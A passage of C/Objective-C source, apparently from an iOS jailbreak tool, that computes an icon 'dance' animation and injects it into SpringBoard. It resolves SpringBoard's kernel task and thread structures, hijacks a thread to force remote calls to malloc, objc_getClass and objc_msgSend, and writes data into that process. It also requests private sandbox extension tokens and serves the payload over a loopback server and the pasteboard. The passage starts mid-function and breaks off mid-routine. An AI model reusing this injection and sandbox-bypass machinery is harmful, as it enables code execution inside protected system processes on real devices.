    double W = rw, H = rh;
    double D = MaxY + 0.04;
    double d2 = H * 0.94 / D;
    double halfW = W * 0.5;
    double chk = d2 * (MaxLocalX + MaxRootX);
    double scaleXY;
    if (chk <= halfW) {
        double s2 = d2 * 1.35;
        scaleXY = (s2 < d2) ? s2 : d2;
    } else {
        double frac = 0.0;
        if (MaxRootX > 0.001) {
            double k = (halfW / d2 - MaxLocalX) / MaxRootX;
            if (k >= 0.0) frac = (k < 1.0) ? k : 1.0;
        }
        double s = (MaxLocalX * d2 > halfW) ? (halfW / MaxLocalX) : d2;
        double s2 = s * 1.35;
        scaleXY = (s2 < d2) ? s2 : d2;
        if (frac < 1.0) {
            double shift = (frac - 1.0) * pts[8][0];
            for (int k = 0; k < 18; k++) pts[k][0] += shift;
        }
    }
    double yOff = (0.94 * H - scaleXY * D) * 0.5;
    if (yOff < 0.0) yOff = 0.0;
    double midX = rx + W * 0.5;
    double baseY = (ry + H) + H * (-0.03) - yOff;
    double minX8 = rx + 8.0;
    double maxXm8 = rx + W - 8.0;
    static const double wts[6] = {
        0.5340707511102649, 0.3, 0.4, 0.4, 0.43, 0.43
    };
    const double totalW = 2.4940707511102653;
    long counts[6];
    long sum = 0;
    long n1 = count - 1;
    double dn1 = (double)n1;
    for (int k = 0; k < 6; k++) {
        double v = wts[k] * dn1 / totalW;
        long c = (long)llround(v);
        if (c < 1) c = 1;
        counts[k] = c;
        sum += c;
    }
    if (sum >= count) {
        long guard = 0;
        while (guard++ < 2000) {
            int best = -1;
            double bestR = -1.0;
            for (int k = 0; k < 6; k++) {
                if (counts[k] >= 2) {
                    double r = (double)counts[k] / wts[k];
                    if (r > bestR) { bestR = r; best = k; }
                }
            }
            if (best < 0) break;
            counts[best] -= 1;
            long oldSum = sum;
            sum -= 1;
            if (oldSum <= count) break;
        }
    }
    {
        long guard = 0;
        while (sum < count - 1 && guard++ < 2000) {
            int best = 0;
            double bestR = (double)counts[0] / wts[0];
            for (int k = 1; k < 6; k++) {
                double r = (double)counts[k] / wts[k];
                if (r < bestR) { bestR = r; best = k; }
            }
            counts[best] += 1;
            sum += 1;
        }
    }
    double spacing = scaleXY * 2.4940707511102653 /
        (double)((n1 > 1) ? n1 : 1);
    double iconScale = spacing / baseIconSize * 1.18 * 1.25;
    if (iconScale < 0.38) iconScale = 0.38;
    else if (iconScale > 0.72) iconScale = 0.72;
    long n = count < 128 ? count : 128;
    cxk_pose_t tmp[128];
    memset(tmp, 0, sizeof(tmp));
    // mapper
#define CXK_MAP(ix, iy, ox, oy) do { \
        double _X = (ix) * scaleXY + midX; \
        if (_X > maxXm8) _X = maxXm8; \
        if (_X < minX8) _X = minX8; \
        double _Y = baseY - (iy) * scaleXY; \
        (ox) = _X; (oy) = _Y; \
    } while (0)
    // ball pose
    {
        double bx, by;
        CXK_MAP(pts[17][0], pts[17][1], bx, by);
        double bs = iconScale * 1.75;
        if (bs > 1.05) bs = 1.05;
        tmp[0].x = bx; tmp[0].y = by;
        tmp[0].rot = t * 5.0;
        tmp[0].scale = bs;
        tmp[0].alpha = mv;
        tmp[0].z = 2000.0;
    }
    long pidx = 1;
    long c0 = counts[0];
    double avgX = (pts[0][0] + pts[15][0] + pts[16][0]) / 3.0;
    double avgY = (pts[0][1] + pts[15][1] + pts[16][1]) / 3.0;
    double rot0 = atan2(0.43, 0.43) * 0.6;
    for (long j = 0; j < c0 && pidx < n; j++) {
        double x = avgX, y = avgY;
        if (c0 >= 3) {
            double ang = (double)j * 6.283185307179586 / (double)c0 +
                         1.5707963267948966;
            x = avgX + cos(ang) * 0.085;
            y = avgY + sin(ang) * 0.085;
        }
        double X, Y;
        CXK_MAP(x, y, X, Y);
        tmp[pidx].x = X; tmp[pidx].y = Y;
        tmp[pidx].rot = rot0;
        tmp[pidx].scale = iconScale;
        tmp[pidx].alpha = 1.0;
        tmp[pidx].z = (double)j + 900.0;
        pidx++;
    }
    double rot1 = rot0 * 0.6;
    double chain[8];
    // group1: [pts1, pts8] z=500 rot=rot1
    chain[0] = pts[1][0]; chain[1] = pts[1][1];
    chain[2] = pts[8][0]; chain[3] = pts[8][1];
    cxk_emit_polyline(tmp, &pidx, n, scaleXY, midX, baseY, minX8, maxXm8,
                      iconScale, chain, 2, counts[1], 500.0, rot1);
    // group2: [pts1, pts2, pts4, pts6] z=1000 rot=0
    chain[0] = pts[1][0]; chain[1] = pts[1][1];
    chain[2] = pts[2][0]; chain[3] = pts[2][1];
    chain[4] = pts[4][0]; chain[5] = pts[4][1];
    chain[6] = pts[6][0]; chain[7] = pts[6][1];
    cxk_emit_polyline(tmp, &pidx, n, scaleXY, midX, baseY, minX8, maxXm8,
                      iconScale, chain, 4, counts[2], 1000.0, 0.0);
    // group3: [pts1, pts3, pts5, pts7] z=1100
    chain[0] = pts[1][0]; chain[1] = pts[1][1];
    chain[2] = pts[3][0]; chain[3] = pts[3][1];
    chain[4] = pts[5][0]; chain[5] = pts[5][1];
    chain[6] = pts[7][0]; chain[7] = pts[7][1];
    cxk_emit_polyline(tmp, &pidx, n, scaleXY, midX, baseY, minX8, maxXm8,
                      iconScale, chain, 4, counts[3], 1100.0, 0.0);
    // group4: [pts9, pts11, pts13] z=300
    chain[0] = pts[9][0]; chain[1] = pts[9][1];
    chain[2] = pts[11][0]; chain[3] = pts[11][1];
    chain[4] = pts[13][0]; chain[5] = pts[13][1];
    cxk_emit_polyline(tmp, &pidx, n, scaleXY, midX, baseY, minX8, maxXm8,
                      iconScale, chain, 3, counts[4], 300.0, 0.0);
    // group5: [pts10, pts12, pts14] z=200
    chain[0] = pts[10][0]; chain[1] = pts[10][1];
    chain[2] = pts[12][0]; chain[3] = pts[12][1];
    chain[4] = pts[14][0]; chain[5] = pts[14][1];
    cxk_emit_polyline(tmp, &pidx, n, scaleXY, midX, baseY, minX8, maxXm8,
                      iconScale, chain, 3, counts[5], 200.0, 0.0);
    // rest poses at pts8
    {
        double X, Y;
        CXK_MAP(pts[8][0], pts[8][1], X, Y);
        while (pidx < n) {
            tmp[pidx].x = X; tmp[pidx].y = Y;
            tmp[pidx].rot = 0.0;
            tmp[pidx].scale = iconScale;
            tmp[pidx].alpha = 1.0;
            tmp[pidx].z = 100.0;
            pidx++;
        }
    }
    // insert ball at ballIndex
    long bIdx = ballIndex > 0 ? ballIndex : 0;
    long last = n - 1;
    if (bIdx > last) bIdx = last;
    long total = (n > 1) ? n : 1;
    long shift = bIdx;
    long src = 1;
    for (long k = 0; k < total; k++) {
        if (shift == 0) out[k] = tmp[0];
        else out[k] = tmp[src++];
        shift--;
    }
#undef CXK_MAP
}

// ---- loopback HTTP server in Terminus app ----
static NSData *g_cxkArchive = nil;
static volatile int g_cxkSrvRun = 0;

static void *cxk_srv_thread(void *arg)
{
    int lfd = (int)(intptr_t)arg;
    while (g_cxkSrvRun) {
        int c = accept(lfd, NULL, NULL);
        if (c < 0) {
            if (!g_cxkSrvRun) break;
            usleep(20000);
            continue;
        }
        NSData *data = g_cxkArchive;
        if (data.length > 0) {
            const uint8_t *p = (const uint8_t *)data.bytes;
            size_t rem = data.length;
            while (rem > 0) {
                ssize_t w = send(c, p, rem, 0);
                if (w <= 0) break;
                p += w;
                rem -= (size_t)w;
            }
        } else {
            const char *r = "HTTP/1.0 404 Not Found\r\nContent-Length: 0\r\n"
                            "Connection: close\r\n\r\n";
            send(c, r, strlen(r), 0);
        }
        close(c);
    }
    return NULL;
}

static void *cxk_sender_thread(void *arg)
{
    (void)arg;
    usleep(400000);
    NSData *data = g_cxkArchive;
    if (data.length == 0) return NULL;
    int fd = socket(AF_INET, SOCK_STREAM, 0);
    if (fd < 0) return NULL;
    struct sockaddr_in a;
    memset(&a, 0, sizeof(a));
    a.sin_len = sizeof(a);
    a.sin_family = AF_INET;
    a.sin_port = htons(55555);
    a.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    int cr = -1;
    for (int i = 0; i < 25 && cr != 0; i++) {
        cr = connect(fd, (struct sockaddr *)&a, sizeof(a));
        if (cr != 0) usleep(100000);
    }
    if (cr == 0) {
        const uint8_t *p = (const uint8_t *)data.bytes;
        size_t rem = data.length;
        while (rem > 0) {
            ssize_t w = send(fd, p, rem, 0);
            if (w <= 0) break;
            p += w;
            rem -= (size_t)w;
        }
    }
    close(fd);
    return NULL;
}

static void cxk_start_sender(void)
{
    pthread_t th;
    if (pthread_create(&th, NULL, cxk_sender_thread, NULL) == 0)
        pthread_detach(th);
}

static int cxk_start_server(uint16_t *portOut)
{
    int fd = socket(AF_INET, SOCK_STREAM, 0);
    if (fd < 0) return -1;
    int one = 1;
    setsockopt(fd, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one));
    struct sockaddr_in a;
    memset(&a, 0, sizeof(a));
    a.sin_len = sizeof(a);
    a.sin_family = AF_INET;
    a.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    a.sin_port = 0;
    if (bind(fd, (struct sockaddr *)&a, sizeof(a)) != 0) {
        close(fd);
        return -1;
    }
    if (listen(fd, 4) != 0) {
        close(fd);
        return -1;
    }
    socklen_t al = sizeof(a);
    if (getsockname(fd, (struct sockaddr *)&a, &al) != 0) {
        close(fd);
        return -1;
    }
    *portOut = ntohs(a.sin_port);
    {
        int tfd = socket(AF_INET, SOCK_STREAM, 0);
        if (tfd >= 0) {
            int cr = connect(tfd, (struct sockaddr *)&a, sizeof(a));
            NSLog(@"[rc] dance: local self-connect test ret=%d port=%u", cr,
                  (unsigned)*portOut);
            close(tfd);
        }
    }
    g_cxkSrvRun = 1;
    pthread_t th;
    if (pthread_create(&th, NULL, cxk_srv_thread, (void *)(intptr_t)fd) != 0) {
        close(fd);
        return -1;
    }
    pthread_detach(th);
    return 0;
}


static NSData *cxk_build_payload(int N, long ballIdx, double stageX,
                                 double stageY, double stageW, double stageH,
                                 double baseSize, char *pathOut, size_t pathCap,
                                 char *tokenOut, size_t tokenCap)
{
    if (tokenOut && tokenCap > 0) tokenOut[0] = 0;
    const double T_Intro = 0.65;
    const double T_Dance = 16.8;
    const double T_Return = 0.55;
    const double T_Total = T_Intro + T_Dance + T_Return;
    const int NF = 451;
    NSMutableArray *posXArrs = [NSMutableArray arrayWithCapacity:N];
    NSMutableArray *posYArrs = [NSMutableArray arrayWithCapacity:N];
    NSMutableArray *rotArrs = [NSMutableArray arrayWithCapacity:N];
    NSMutableArray *scArrs = [NSMutableArray arrayWithCapacity:N];
    NSMutableArray *opArrs = [NSMutableArray arrayWithCapacity:N];
    for (int i = 0; i < N; i++) {
        [posXArrs addObject:[NSMutableArray arrayWithCapacity:NF]];
        [posYArrs addObject:[NSMutableArray arrayWithCapacity:NF]];
        [rotArrs addObject:[NSMutableArray arrayWithCapacity:NF]];
        [scArrs addObject:[NSMutableArray arrayWithCapacity:NF]];
        [opArrs addObject:[NSMutableArray arrayWithCapacity:(i == ballIdx ? NF : 0)]];
    }
    double homeX[128], homeY[128], homeZ[128];
    memset(homeX, 0, sizeof(homeX));
    memset(homeY, 0, sizeof(homeY));
    memset(homeZ, 0, sizeof(homeZ));
    {
        double midX = stageX + stageW * 0.5;
        double midY = stageY + stageH * 0.5;
        for (int i = 0; i < N; i++) {
            double ang = (double)i * 2.3999632297286533;
            double rad = 18.0 + 14.0 * (double)(i % 7);
            homeX[i] = midX + cos(ang) * rad;
            homeY[i] = midY + sin(ang) * rad;
        }
    }
    cxk_pose_t poses[128];
    for (int k = 0; k < NF; k++) {
        double t = (double)k * 0.04;
        double ptime;
        double s = 0.0;
        int mode;
        if (t < T_Intro) {
            mode = 0;
            ptime = t * 0.35;
            double u = t / T_Intro;
            if (u < 0.0) u = 0.0;
            if (u > 1.0) u = 1.0;
            s = (u < 0.5) ? (4.0 * u * u * u)
                          : (1.0 - pow(-2.0 * u + 2.0, 3.0) * 0.5);
        } else if (t < T_Intro + T_Dance) {
            mode = 1;
            ptime = 0.2275 + (t - T_Intro);
        } else {
            mode = 2;
            ptime = 0.2275 + T_Dance;
            double u = (t - (T_Intro + T_Dance)) / T_Return;
            if (u < 0.0) u = 0.0;
            if (u > 1.0) u = 1.0;
            s = (u < 0.5) ? (4.0 * u * u * u)
                          : (1.0 - pow(-2.0 * u + 2.0, 3.0) * 0.5);
        }
        cxk_compute_poses(ptime, stageX, stageY, stageW, stageH, baseSize,
                          ballIdx, N, poses);
        for (int i = 0; i < N; i++) {
            double px = poses[i].x, py = poses[i].y;
            double rot = poses[i].rot, sc = poses[i].scale;
            double alpha = poses[i].alpha;
            if (mode == 0) {
                px = homeX[i] + (px - homeX[i]) * s;
                py = homeY[i] + (py - homeY[i]) * s;
                rot = rot * s;
                sc = 1.0 + (sc - 1.0) * s;
                alpha = 1.0 + (alpha - 1.0) * s;
                homeZ[i] = poses[i].z;
            } else if (mode == 2) {
                double startRot = poses[i].rot;
                startRot = fmod(startRot, 6.283185307179586);
                if (startRot > M_PI) startRot -= 6.283185307179586;
                if (startRot < -M_PI) startRot += 6.283185307179586;
                px = px + (homeX[i] - px) * s;
                py = py + (homeY[i] - py) * s;
                rot = startRot * (1.0 - s);
                sc = sc + (1.0 - sc) * s;
                alpha = alpha + (1.0 - alpha) * s;
            } else {
                homeZ[i] = poses[i].z;
            }
            [(NSMutableArray *)posXArrs[i] addObject:@(px)];
            [(NSMutableArray *)posYArrs[i] addObject:@(py)];
            [(NSMutableArray *)rotArrs[i] addObject:@(rot)];
            [(NSMutableArray *)scArrs[i] addObject:@(sc)];
            if (i == ballIdx) {
                [(NSMutableArray *)opArrs[i] addObject:@(alpha)];
            }
        }
    }
    NSMutableArray *zs = [NSMutableArray arrayWithCapacity:N];
    for (int i = 0; i < N; i++) [zs addObject:@(homeZ[i])];
    NSMutableArray *flags = [NSMutableArray arrayWithCapacity:N];
    for (int i = 0; i < N; i++) {
        double mA = 0.0;
        NSArray *ra = (NSArray *)rotArrs[i];
        for (NSUInteger k = 0; k < ra.count; k++) {
            double v = fabs([ra[k] doubleValue]);
            if (v > mA) mA = v;
        }
        [flags addObject:@(mA > 0.001 ? 1 : 0)];
    }
    double tRet = (T_Intro + T_Dance) / T_Total;
    NSArray *blurVals = @[ @0.0, @0.58, @0.58, @0.0 ];
    NSArray *blurTimes = @[ @0.0, @(T_Intro / T_Total), @(tRet), @1.0 ];
    NSArray *contVals = @[ @1.0, @1.0, @0.0 ];
    NSArray *contTimes = @[ @0.0, @(tRet), @1.0 ];
    NSArray *rootVals = @[ @0.0, @0.0, @1.0 ];
    NSArray *rootTimes = @[ @0.0, @(tRet), @1.0 ];
    NSArray *root = @[ posXArrs, posYArrs, rotArrs, scArrs, opArrs, zs,
                       blurVals, blurTimes, contVals, contTimes, rootVals,
                       rootTimes, flags ];
    NSError *archErr = nil;
    NSData *archData = [NSKeyedArchiver archivedDataWithRootObject:root
                                             requiringSecureCoding:NO
                                                             error:&archErr];
    NSLog(@"[rc] dance: archive=%lu bytes dom=%@ code=%ld err=%@ N=%d ball=%ld",
          (unsigned long)archData.length, archErr.domain, (long)archErr.code,
          archErr.localizedDescription, N, ballIdx);
    if (!archData.length) return nil;
    g_cxkArchive = archData;
    NSString *docPath = [NSHomeDirectory()
        stringByAppendingPathComponent:@"Documents/cxk_dance.bin"];
    [archData writeToFile:docPath atomically:YES];
    {
        UIPasteboard *pb = [UIPasteboard generalPasteboard];
        [pb setData:archData forPasteboardType:@"com.cxk.dance"];
        NSData *rd = [pb dataForPasteboardType:@"com.cxk.dance"];
        NSLog(@"[rc] dance: pb write len=%lu readback=%lu cc=%ld",
              (unsigned long)archData.length, (unsigned long)rd.length,
              (long)pb.changeCount);
    }
    if (tokenOut && tokenCap > 1) {
        typedef const char *(*cxk_issue_t)(const char *, const char *,
                                           uint32_t);
        void *sbLib = dlopen("/usr/lib/libsystem_sandbox.dylib", RTLD_NOW);
        cxk_issue_t issueFn = (cxk_issue_t)dlsym(RTLD_DEFAULT,
                                            "sandbox_extension_issue_file");
        if (!issueFn && sbLib)
            issueFn = (cxk_issue_t)dlsym(sbLib,
                                         "sandbox_extension_issue_file");
        NSLog(@"[rc] dance: ext issueFn=%p sbLib=%p", issueFn, sbLib);
        if (issueFn) {
            const char *classes[3] = {
                "com.apple.app-sandbox.read",
                "com.apple.app-sandbox.read-write",
                "com.apple.sandbox.application",
            };
            for (int ci = 0; ci < 3 && tokenOut[0] == 0; ci++) {
                errno = 0;
                const char *tok = issueFn(classes[ci],
                                          docPath.fileSystemRepresentation, 0);
                int e = errno;
                size_t tl = tok ? strlen(tok) : 0;
                NSLog(@"[rc] dance: ext[%d] %s tok=%p len=%zu errno=%d",
                      ci, classes[ci], tok, tl, e);
                if (tok && tl > 0 && tl + 1 < tokenCap)
                    memcpy(tokenOut, tok, tl + 1);
            }
        }
        if (tokenOut[0]) {
            typedef int64_t (*cxk_consume_t)(const char *);
            void *sbl2 = dlopen("/usr/lib/libsystem_sandbox.dylib",
                                RTLD_NOW);
            cxk_consume_t consumeFn = (cxk_consume_t)dlsym(RTLD_DEFAULT,
                                            "sandbox_extension_consume");
            if (!consumeFn && sbl2)
                consumeFn = (cxk_consume_t)dlsym(sbl2,
                                            "sandbox_extension_consume");
            const char *tok2 = issueFn("com.apple.app-sandbox.read",
                                       docPath.fileSystemRepresentation, 0);
            int64_t sh = (consumeFn && tok2) ? consumeFn(tok2) : -2;
            NSLog(@"[rc] dance: ext self-consume fn=%p tok2=%p handle=%lld",
                  consumeFn, tok2, (long long)sh);
        }
    }
    if (pathOut && pathCap > 1) {
        const char *dp = docPath.fileSystemRepresentation;
        snprintf(pathOut, pathCap, "%s", dp);
    }
    return archData;
}

static int rc_run_icon_dance(void (^progress)(NSInteger stage))
{
    int rc = -1;
    NSData *archData = nil;
    jbinfo_initialize_boot_constants();
    if (progress) progress(0);
    uint64_t proc = rc_cached_sb_proc();
    BOOL fromCache = proc != 0;
    if (!proc) proc = rc_proc_by_name("SpringBoard");
    if (!proc) {
        NSLog(@"[rc] dance: SpringBoard not found");
        return -1;
    }
    uint64_t task = 0, thread = 0, tro = 0;
    uint32_t pid = 0;
    int nthreads = 0;
    for (int attempt = 0; attempt < 2; attempt++) {
        task = proc_task(proc);
        pid = rc32_safe(proc +
            (koffsetof(proc, pid) ? koffsetof(proc, pid) : 0x60));
        uint64_t threads[16];
        nthreads = rc_task_threads2(task, threads, 16);
        thread = nthreads > 0 ? threads[0] : 0;
        tro = thread ? rc_tro_of(thread) : 0;
        NSLog(@"[rc] dance: proc=%#llx task=%#llx pid=%u threads=%d tro=%#llx",
              proc, task, pid, nthreads, tro);
        if (nthreads >= 1 && tro) {
            rc_store_sb_proc(proc, (int32_t)pid);
            break;
        }
        if (!fromCache) break;
        [[NSFileManager defaultManager] removeItemAtPath:rc_sb_cache_path()
                                                   error:NULL];
        fromCache = NO;
        proc = rc_proc_by_name("SpringBoard");
        if (!proc) return -1;
    }
    if (nthreads < 1 || !tro) return -1;

    g_rcMsgSend = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "objc_msgSend");
    uint64_t setjmpFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "setjmp");
    if (!setjmpFn) setjmpFn =
        (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "_setjmp");
    uint64_t mallocFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "malloc");
    uint64_t memsetFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "memset");
    uint64_t atofFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "atof");
    uint64_t strtofFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "strtof");
    uint64_t lroundFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "lround");
    uint64_t objcGetClassFn =
        (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "objc_getClass");
    uint64_t socketFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "socket");
    uint64_t connectFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "connect");
    uint64_t readFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "read");
    uint64_t closeFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "close");
    uint64_t bindFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "bind");
    uint64_t listenFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "listen");
    uint64_t acceptFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "accept");
    uint64_t openFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "open");
    uint64_t strlenFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "strlen");
    uint64_t sbConsumeFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT,
                                            "sandbox_extension_consume");
    if (!sbConsumeFn) {
        void *sbl = dlopen("/usr/lib/libsystem_sandbox.dylib", RTLD_NOW);
        if (sbl) sbConsumeFn = (uint64_t)(uintptr_t)dlsym(
            sbl, "sandbox_extension_consume");
    }
    uint64_t rectWGetFn =
        (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "CGRectGetWidth");
    uint64_t rectHGetFn =
        (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "CGRectGetHeight");
    NSLog(@"[rc] dance: syms msgSend=%#llx setjmp=%#llx malloc=%#llx "
          "atof=%#llx strtof=%#llx lround=%#llx rectW=%#llx rectH=%#llx "
          "sock=%#llx conn=%#llx read=%#llx close=%#llx bind=%#llx "
          "listen=%#llx accept=%#llx open=%#llx consume=%#llx",
          g_rcMsgSend, setjmpFn, mallocFn, atofFn, strtofFn, lroundFn,
          rectWGetFn, rectHGetFn, socketFn, connectFn, readFn, closeFn,
          bindFn, listenFn, acceptFn, openFn, sbConsumeFn);
    if (!g_rcMsgSend || !setjmpFn || !mallocFn || !memsetFn || !atofFn ||
        !strtofFn || !lroundFn || !objcGetClassFn || !rectWGetFn ||
        !rectHGetFn || !socketFn || !connectFn || !readFn || !closeFn ||
        !bindFn || !listenFn || !acceptFn || !openFn) {
        NSLog(@"[rc] dance: missing symbol");
        return -1;
    }

    uint16_t port = 0;
    if (cxk_start_server(&port) != 0) {
        NSLog(@"[rc] dance: loopback server failed");
        return -1;
    }
    NSLog(@"[rc] dance: loopback http port=%u", (unsigned)port);

    // Classes (shared cache VAs are valid in SpringBoard too)
    uint64_t appCls = rc_nsclass("UIApplication");
    uint64_t winCls = rc_nsclass("UIWindow");
    uint64_t viewCls = rc_nsclass("UIView");
    uint64_t blurCls = rc_nsclass("UIBlurEffect");
    uint64_t vizCls = rc_nsclass("UIVisualEffectView");
    uint64_t colorCls = rc_nsclass("UIColor");
    uint64_t strCls = rc_nsclass("NSString");
    uint64_t arrCls = rc_nsclass("NSArray");
    uint64_t valCls = rc_nsclass("NSValue");
    uint64_t urlCls = rc_nsclass("NSURL");
    uint64_t dataCls = rc_nsclass("NSData");
    uint64_t unarchCls = rc_nsclass("NSKeyedUnarchiver");
    uint64_t animCls = rc_nsclass("CAKeyframeAnimation");
    uint64_t txCls = rc_nsclass("CATransaction");
    if (!appCls || !winCls || !viewCls || !blurCls || !vizCls || !colorCls ||
        !strCls || !arrCls || !valCls || !urlCls || !dataCls || !unarchCls ||
        !animCls || !txCls) {
        NSLog(@"[rc] dance: class resolution failed");
        return -1;
    }

    // Local timeline
    const double T_Intro = 0.65;
    const double T_Dance = 16.8;
    const double T_Return = 0.55;
    const double T_Total = T_Intro + T_Dance + T_Return;   // 18.0
    const int NF = 451;                                    // 0..18.0 @25Hz

    rc_session s;
    if (!rc_session_start(&s, thread, tro, task)) {
        NSLog(@"[rc] dance: session start failed");
        return -1;
    }
    if (progress) progress(1);
    double sliceStart = rc_mono_now();

    // Planted SB scratch buffer
    char tbl[2048];
    memset(tbl, 0, sizeof(tbl));
    size_t offPos = 0, offZPos = 0, offXfKey = 0, offOpKey = 0;
    size_t offAnimKey = 0, offOpAnimKey = 0, offRectType = 0;
    size_t offDur = 0, offWLevel = 0, offZero = 0, offOne = 0, offT0 = 0;
    size_t offUrl = 0, offPasteType = 0, offPath = 0, offRectA = 0, offRectB = 0;
    size_t offSock = 0, offSock2 = 0, offToken = 0;
    size_t offClsCtrl = 0, offClsIV = 0, offClsILV = 0, offKeyScroll = 0;
    size_t offKeyX = 0, offKeyY = 0, offKeyRot = 0, offKeySc = 0;
    size_t offKeyIconViews = 0, offDelay = 0;
    size_t cur = 0;
    #define PUTS(s_) do { size_t l_ = strlen(s_) + 1; memcpy(tbl + cur, s_, l_); cur += l_; } while (0)
    offPos = cur; PUTS("position");
    offZPos = cur; PUTS("zPosition");
    offXfKey = cur; PUTS("transform");
    offOpKey = cur; PUTS("opacity");
    offAnimKey = cur; PUTS("cxk");
    offOpAnimKey = cur; PUTS("cxkop");
    offRectType = cur; PUTS("{CGRect={CGPoint=dd}{CGSize=dd}}");
    cur = (cur + 7) & ~(size_t)7;
    offDur = cur; cur += 16;
    offWLevel = cur; cur += 16;
    offZero = cur; PUTS("0");
    cur = (cur + 7) & ~(size_t)7;
    offOne = cur; PUTS("1.0");
    cur = (cur + 7) & ~(size_t)7;
    offT0 = cur; cur += 32;
    offUrl = cur;
    snprintf(tbl + cur, sizeof(tbl) - cur, "http://127.0.0.1:%u/cxk",
             (unsigned)port);
    cur += strlen(tbl + cur) + 1;
    offPasteType = cur; PUTS("com.cxk.dance");
    offClsCtrl = cur; PUTS("SBIconController");
    offClsIV = cur; PUTS("SBIconView");
    offClsILV = cur; PUTS("SBIconListView");
    offKeyScroll = cur; PUTS("scrollView");
    offKeyX = cur; PUTS("position.x");
    offKeyY = cur; PUTS("position.y");
    offKeyRot = cur; PUTS("transform.rotation.z");
    offKeySc = cur; PUTS("transform.scale");
    offKeyIconViews = cur; PUTS("iconViews");
    offDelay = cur; PUTS("48.0");
    cur = (cur + 7) & ~(size_t)7;
    offPath = cur; cur += 320;
    cur = (cur + 15) & ~(size_t)15;
    offToken = cur; cur += 640;
    cur = (cur + 15) & ~(size_t)15;
    offRectA = cur; cur += 32;
    offRectB = cur; cur += 32;
    cur = (cur + 15) & ~(size_t)15;
    offSock = cur; cur += 16;
    {
        uint8_t *skp = (uint8_t *)tbl + offSock;
        skp[0] = 16;
        skp[1] = 2;
        skp[2] = (uint8_t)((port >> 8) & 0xff);
        skp[3] = (uint8_t)(port & 0xff);
        skp[4] = 127; skp[5] = 0; skp[6] = 0; skp[7] = 1;
    }
    offSock2 = cur; cur += 16;
    {
        uint8_t *skp = (uint8_t *)tbl + offSock2;
        skp[0] = 16;
        skp[1] = 2;
        skp[2] = (uint8_t)((55555 >> 8) & 0xff);
        skp[3] = (uint8_t)(55555 & 0xff);
        skp[4] = 127; skp[5] = 0; skp[6] = 0; skp[7] = 1;
    }
    #undef PUTS
    if (cur > sizeof(tbl)) {
        NSLog(@"[rc] dance: table overflow");
        goto out_sess;
    }
    uint64_t buf = rc_session_call(&s, mallocFn, (uint64_t[]){0x1000}, 1, 8000);
    NSLog(@"[rc] dance: remote buf=%#llx", buf);
    if (!buf) goto out_sess;
    rc_session_call(&s, memsetFn, (uint64_t[]){buf, 0, 0x1000}, 3, 8000);
    {
        int chunks = (int)((cur + RC_SPILL_BYTES - 1) / RC_SPILL_BYTES);
        for (int i = 0; i < chunks; i++) {
            uint64_t data[10] = {0};
            size_t chunk = cur - (size_t)i * RC_SPILL_BYTES;
            if (chunk > RC_SPILL_BYTES) chunk = RC_SPILL_BYTES;
            memcpy(data, tbl + (size_t)i * RC_SPILL_BYTES, chunk);
            rc_session_call_data(&s, setjmpFn,
                (uint64_t[]){buf + (uint64_t)i * RC_SPILL_STRIDE},
                1, data, 10, 8000);
        }
    }
    uint64_t ctrlCls = rc_session_call(&s, objcGetClassFn,
        (uint64_t[]){buf + offClsCtrl}, 1, 8000);
    uint64_t clsIV = rc_session_call(&s, objcGetClassFn,
        (uint64_t[]){buf + offClsIV}, 1, 8000);
    uint64_t clsILV = rc_session_call(&s, objcGetClassFn,
        (uint64_t[]){buf + offClsILV}, 1, 8000);
    NSLog(@"[rc] dance: remote SBIconController=%#llx SBIconView=%#llx "
          "SBIconListView=%#llx", ctrlCls, clsIV, clsILV);
    if (!ctrlCls || !clsIV || !clsILV) goto out_sess;
    // helpers
#define SB_STR(off) (buf + (uint64_t)(off))
#define SLICE() do { if (rc_mono_now() - sliceStart > RC_SLICE_SEC) { \
        if (!rc_pause_slice(&s)) goto out_sess; sliceStart = rc_mono_now(); } \
    } while (0)
    // host app + window
    uint64_t app = rc_msg(&s, appCls, "sharedApplication", 0, 0, 0, 0, 0);
    uint64_t wins = app ? rc_msg(&s, app, "windows", 0, 0, 0, 0, 0) : 0;
    uint64_t hostWin = wins ? rc_msg(&s, wins, "firstObject", 0, 0, 0, 0, 0)
                            : 0;
    NSLog(@"[rc] dance: app=%#llx wins=%#llx hostWin=%#llx", app, wins,
          hostWin);
    if (!hostWin) goto out_sess;
    // window bounds (CGRect d0..d3 -> width / height)
    rc_msg(&s, hostWin, "bounds", 0, 0, 0, 0, 0);
    int64_t W = (int64_t)rc_session_call(&s, rectWGetFn, NULL, 0, 8000);
    W = (int64_t)rc_session_call(&s, lroundFn, NULL, 0, 8000);
    rc_msg(&s, hostWin, "bounds", 0, 0, 0, 0, 0);
    rc_session_call(&s, rectHGetFn, NULL, 0, 8000);
    int64_t H = (int64_t)rc_session_call(&s, lroundFn, NULL, 0, 8000);
    rc_msg(&s, hostWin, "safeAreaInsets", 0, 0, 0, 0, 0);
    int64_t topInset = (int64_t)rc_session_call(&s, lroundFn, NULL, 0, 8000);
    rc_msg(&s, hostWin, "safeAreaInsets", 0, 0, 0, 0, 0);
